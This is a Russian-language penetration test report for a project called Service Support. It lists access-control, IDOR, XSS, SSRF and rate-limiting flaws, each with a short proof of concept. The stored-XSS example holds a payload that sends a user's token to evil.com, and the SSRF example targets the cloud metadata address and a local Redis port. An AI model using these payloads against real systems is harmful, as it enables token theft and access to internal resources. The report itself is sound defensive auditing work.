# Отчет по аудиту безопасности и тестированию на проникновение
**Проект:** Service Support
**Роль:** Lead Security Engineer

---

## 1. Критические уязвимости (Critical)

### 1.1. Полный обход RBAC и Privilege Escalation (Эскалация привилегий)
* **Описание:** Маршруты управления группами (`/api/rbac`) отсутствуют в списке контроля доступа (`MODULE_ROUTE_MAPPING` в `rbac_middleware.py`). Из-за этого Middleware пропускает запросы без проверки `target_module`. На уровне эндпоинта (`router.put("/groups/{group_id}")`) стоит базовая зависимость `Depends(get_current_user)`, не проверяющая конкретных прав.
* **PoC (Proof of Concept):** Любой авторизованный пользователь может отправить `PUT /api/rbac/groups/{my_group_id}` с payload `{"permissions": {"_access": "write"}}`. Это немедленно наделяет его группу правами суперадмина на всю систему.

### 1.2. Unauthenticated Data Modification (Неавторизованное изменение схем)
* **Описание:** Роутер `/api/forms` не описан в `MODULE_ROUTE_MAPPING`. В его эндпоинтах (например, `save_form_schema` в `forms.py`) полностью отсутствует проверка `Depends(get_current_user)`.
* **PoC:** Анонимный неавторизованный пользователь отправляет `PUT /api/forms/schema/{company_id}` и полностью перезаписывает JSON- и UI-схемы тикетов, нарушая работу клиентов.

---

## 2. Уязвимости высокого риска (High)

### 2.1. IDOR и отсутствие изоляции арендаторов (Tenant Isolation)
* **Описание:** Эндпоинты базы знаний проверяют привилегию (`portfolio.kb = "write"`), но не проверяют, имеет ли пользователь из своей `company_id` право изменять статьи *другой* компании.
* **PoC:** Пользователь "Компании А" отправляет запрос `GET /api/companies/{uuid_Компании_Б}/articles` (или `PUT/DELETE`) и свободно управляет чужой корпоративной базой знаний.

### 2.2. Unauthenticated Information Disclosure (Утечка данных через поиск)
* **Описание:** Маршрут поиска по базе знаний (`/api/search` в `knowledge.py`) не защищен RBAC-middleware и не запрашивает токен `Depends(get_current_user)`.
* **PoC:** Аноним отправляет `GET /api/search?q=*` и получает доступ к фрагментам всех статей базы знаний всех компаний-клиентов.

### 2.3. Stored Cross-Site Scripting (XSS) в "Базе знаний"
* **Описание:** Бэкенд сохраняет сырой HTML в `content` без фильтрации. На фронтенде (`SmartArticleRenderer.tsx`) HTML вставляется через `dangerouslySetInnerHTML`.
* **PoC:** Атакующий создает статью с нагрузкой `<img src="x" onerror="fetch('http://evil.com/?c='+localStorage.getItem('token'))">`. При её просмотре администратором токен утечет злоумышленнику.

### 2.4. Server-Side Request Forgery (SSRF) в механизме экспорта DOCX
* **Описание:** В `export_to_docx` (`knowledge_utils.py`) сервер напрямую करताет `requests.get(src)` для любых картинок, если `src` начинается с `http`.
* **PoC:** В статью добавляется картинка `<img src="http://169.254.169.254/latest/meta-data/">` (AWS) или `<img src="http://127.0.0.1:6379/">`. Сервер выполняет запрос к внутренним ресурсам от своего имени.

---

## 3. Средний / Низкий риск (Medium/Low)

### 3.1. Уязвимая логика наследования прав (Inherit / Default Deny)
* **Описание:** `rbac_middleware.py` наследует права от родительских узлов. Если для нового модуля права не прописаны строго, доступ может быть унаследован из широкой родительской категории (нарушение Default Deny).

### 3.2. Отсутствие Rate-Limiting
* **Описание:** Эндпоинт `/api/auth/token` подвержен атакам Brute Force и Password Spraying из-за отсутствия лимита запросов.

### 3.3. Отсутствие строгих Security Headers
* **Описание:** Настроен избыточно открытый CORS (`allow_origins=["*"]`) и нет заголовков `Content-Security-Policy`.
